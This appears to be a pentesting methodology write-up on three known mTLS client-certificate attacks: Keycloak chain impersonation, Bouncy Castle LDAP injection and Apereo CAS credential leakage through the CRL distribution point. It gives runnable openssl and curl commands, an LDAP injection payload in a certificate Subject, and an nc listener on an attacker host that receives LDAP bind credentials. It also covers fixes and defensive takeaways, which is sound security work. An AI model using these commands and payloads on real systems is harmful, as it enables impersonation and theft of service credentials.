# mTLS: Certificate Authentication Attacks — Impersonation, LDAP Injection, Credential Leak

## Overview

Three classes from X.509 metadata processed without sanitization:
1. **Chain impersonation** — CVE-2023-2422 (Keycloak): iterates all certs in TLS chain instead of only first → appended self-signed cert for different user → authorized as that user.
2. **Blind LDAP injection** — CVE-2023-33201 (Bouncy Castle): unsanitized Subject CN interpolated into LDAP queries.
3. **Credential leak via CRLDP** — CVE-2023-28857 (Apereo CAS): attacker-crafted cert CRLDP URL overrides configured LDAP server → app sends bind credentials to attacker host.

Certificate metadata fields = untrusted input regardless of signature verification.

## Indicators of Vulnerability

- App uses mTLS with client certificate auth
- Identity server (Keycloak, Apereo CAS) uses LDAP backend with cert-based auth
- App iterates `getPeerCertificates()` array instead of using only index `[0]`
- Certificate Subject/Issuer used in LDAP filter construction without escaping
- Revocation checking uses LDAP URLs from certificate's CRLDP extension
- mTLS terminated at reverse proxy forwarding cert via HTTP header (`ssl-client-cert`) — any internal host can forge header

## Exploitation Methodology

### CVE-2023-2422: Keycloak Certificate Chain Impersonation

Java's `getPeerCertificates()` returns array where only first cert is signature-verified. If server searches full array for matching `client_id`, appending self-signed cert for different user causes server to authorize as that user.

**Steps:**
1. Obtain/generate valid client cert (`client1.crt`) accepted by server.
2. Generate self-signed cert for target user (`client2`).
3. Concatenate valid cert+key + self-signed cert to form chain.
4. Send mTLS request — TLS verifies `client1`, server iteration selects `client2`.

### CVE-2023-33201: Bouncy Castle LDAP Injection

Bouncy Castle's `X509LDAPCertStoreSpi` constructs LDAP queries using Subject field. Craft cert with Subject CN containing LDAP filter metacharacters.

**Steps:**
1. Issue cert with Subject CN containing LDAP injection (e.g., `CN=Client*)(userPassword=secret`).
2. Present during mTLS handshake.
3. Monitor LDAP results/errors for blind injection (attribute enumeration via boolean conditions).

### CVE-2023-28857: Apereo CAS Credential Leak via CRLDP

Apereo CAS checks revocation against LDAP URLs in cert's CRLDP extension. URL from cert overrides configured server, but configured bind credentials still used.

**Steps:**
1. Craft cert with CRLDP pointing to attacker-controlled LDAP server.
2. Present cert (or inject via `ssl-client-cert` header if mTLS terminated upstream).
3. Listen on attacker LDAP server — Apereo CAS connects with its LDAP bind credentials.

## Example Requests and Responses

### Keycloak Impersonation

```bash
# Generate self-signed cert for target user (client2)
openssl req -newkey rsa:2048 -nodes -x509 -subj /CN=client2 -out client2-fake.crt

# Combine: legitimate cert + key + self-signed cert for target user
cat client1.crt client1.key client2-fake.crt client1.key > chain2.pem

# Send mTLS request — TLS verifies client1, Keycloak selects client2 from chain
curl --tlsv1.2 --tls-max 1.2 --cert chain2.pem -v -i -s -k \
  "https://target.example.com:8443/realms/master/clients-managements/register-node?client_id=client2" \
  -d "client_cluster_host=http://127.0.0.1:1213/"
# If vulnerable: action performed in context of client2, not client1
```

### Bouncy Castle LDAP Injection — Subject CN Payload

```
# Certificate Subject field containing LDAP filter injection
Subject: CN=Client*)(userPassword=123

# Resulting LDAP query (unsanitized):
# (&(cn=Client*)(userPassword=123)(objectClass=pkiUser))
# Injected clause modifies filter logic, may leak LDAP attributes
```

### Apereo CAS CRLDP Credential Leak

```bash
# Step 1: Start listener on attacker-controlled LDAP server
nc -lvp 1389

# Step 2: Craft cert with attacker-controlled CRLDP
# CRLDP extension contains: URI: ldap://attacker.example.com:1389/

# Step 3: Inject via reverse proxy header (if mTLS terminated upstream)
curl -H "ssl-client-cert: <PEM_ENCODED_CRAFTED_CERT>" \
  https://target.example.com/cas/login
# Apereo CAS connects to attacker.example.com:1389 with its LDAP bind credentials
```

### Vulnerable vs. Fixed Java Code

```java
// VULNERABLE: iterates entire peer certificate array
matchedCertificate = Arrays.stream(certs)
    .map(certificate -> certificate.getSubjectDN().getName())
    .filter(subjectdn -> subjectDNPattern.matcher(subjectdn).matches())
    .findFirst();

// FIXED: only first (signature-verified) certificate
X509Certificate cert = certs[0]; // index 0 is peer's certificate
String subjectDN = cert.getSubjectDN().getName();
if (!subjectDNPattern.matcher(subjectDN).matches()) {
    throw new AuthenticationException("Certificate subject does not match");
}
```

## Validation

- **Impersonation (CVE-2023-2422):** Confirm server responds with session/token belonging to `client2` when only `client1` was signature-verified. Check JWT `sub` claim.
- **LDAP injection (CVE-2023-33201):** Demonstrate Subject CN changes query results (blind extraction of `userPassword`, group memberships).
- **Credential leak (CVE-2023-28857):** Capture LDAP bind request on attacker listener showing DN and password.
- **Reverse proxy header injection:** Show forging `ssl-client-cert` bypasses mTLS without private key.

## Key Takeaways

- Certificate metadata fields (Subject CN, Issuer CN, AIA URLs, CRLDP URLs) are untrusted input regardless of signature verification status.
- Use only `certs[0]` from `getPeerCertificates()` for authorization — iterating full chain is design flaw.
- LDAP queries from certificate Subject fields must escape metacharacters (RFC 4515).
- Revocation checking must never use attacker-supplied cert URLs to contact servers receiving sensitive credentials.
- mTLS via forwarded headers (`ssl-client-cert`) eliminates cryptographic guarantees — restrict header to proxy IP only.
- X.509 attack surface: Subject/Issuer CN (injection), AIA URLs (SSRF), CRLDP URLs (SSRF, credential leak), Serial Number (SQL/LDAP injection).
